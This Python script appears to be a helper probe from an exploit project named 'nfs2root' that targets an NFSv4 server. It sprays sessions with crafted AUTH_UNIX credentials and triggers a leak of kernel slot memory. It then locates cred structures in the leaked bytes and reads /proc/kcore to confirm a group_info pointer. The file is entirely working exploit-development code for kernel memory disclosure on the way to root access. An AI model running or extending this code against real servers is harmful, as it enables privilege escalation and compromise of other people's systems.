#!/usr/bin/env python3
"""probe_gi.py -- one-off lab probe: where does the leaked slot cred point?

Primes every slot with uid=0x11111111 and gids 0x22222200+k, leaks the slot
array, then reads the qword at cred+8 with /proc/kcore and scans its page for
the gid sentinel.  Tells us whether that field really is a live group_info.
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import nfs2root_final as F                     # noqa: E402
from gi_bait import KCore                      # noqa: E402

UID = 0x11111111
GIDS = [0x22222200 + k for k in range(14)]


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nf = F.NFS(host, port)
    owner = b"probe-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 4)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]
    r = nf.call(F.compound(b"", [F.create_session(clid, 2, F.CACHED, 42)]))
    st, ops = F.walk(r)
    sid = r[ops[0][2]:ops[0][2] + 16]
    print("[*] session %s" % sid.hex())
    F.CRED[0] = (UID, GIDS, b"probe")
    for i in range(42):
        nf.call(F.compound(b"", [F.sequence(sid, 1, 1, i)]), F.AUTH_UNIX)
    F.CRED[0] = None
    got = F.leak_once(nf, sid, 4, 2, 3, True)
    if not got:
        print("[!] leak failed"); return 3
    blob = got[1]
    print("[*] blob %d bytes" % len(blob))
    hits = []
    for o in range(len(blob) - 24):
        if struct.unpack_from("<I", blob, o)[0] != UID:
            continue
        if struct.unpack_from("<I", blob, o + 4)[0] != 0:
            continue
        if struct.unpack_from("<I", blob, o + 16)[0] != 1:
            continue
        hits.append(o)
    print("[*] cred sentinels at blob offsets: %s" % hits)
    kc = KCore()
    sent = struct.pack("<I", GIDS[0])
    for o in hits[:4]:
        ptr = struct.unpack_from("<Q", blob, o + 8)[0]
        print("    cred@%d ptr@+8 = %#x (align64=%s)"
              % (o, ptr, "yes" if ptr % 64 == 0 else "no"))
        try:
            raw = kc.read(ptr, 0x40)
        except ValueError as e:
            print("      kcore read failed: %s" % e); continue
        print("      raw: %s" % " ".join("%02x" % c for c in raw[:32]))
        usage, ngroups = struct.unpack_from("<iI", raw, 0)
        gids = struct.unpack_from("<14I", raw, 8)
        print("      usage=%d ngroups=%d gids_match=%s"
              % (usage, ngroups, list(gids) == GIDS))
        page = ptr & ~0xfff
        try:
            pg = kc.read(page, 0x1000)
        except ValueError:
            continue
        where = [off for off in range(0, 0x1000 - 4)
                 if pg[off:off + 4] == sent]
        print("      gid sentinel on page %#x: %d occurrence(s) %s"
              % (page, len(where), [hex(w) for w in where[:6]]))
    # Also look for the sentinel anywhere in the 96-stride slot array region
    return 0


if __name__ == "__main__":
    sys.exit(main())
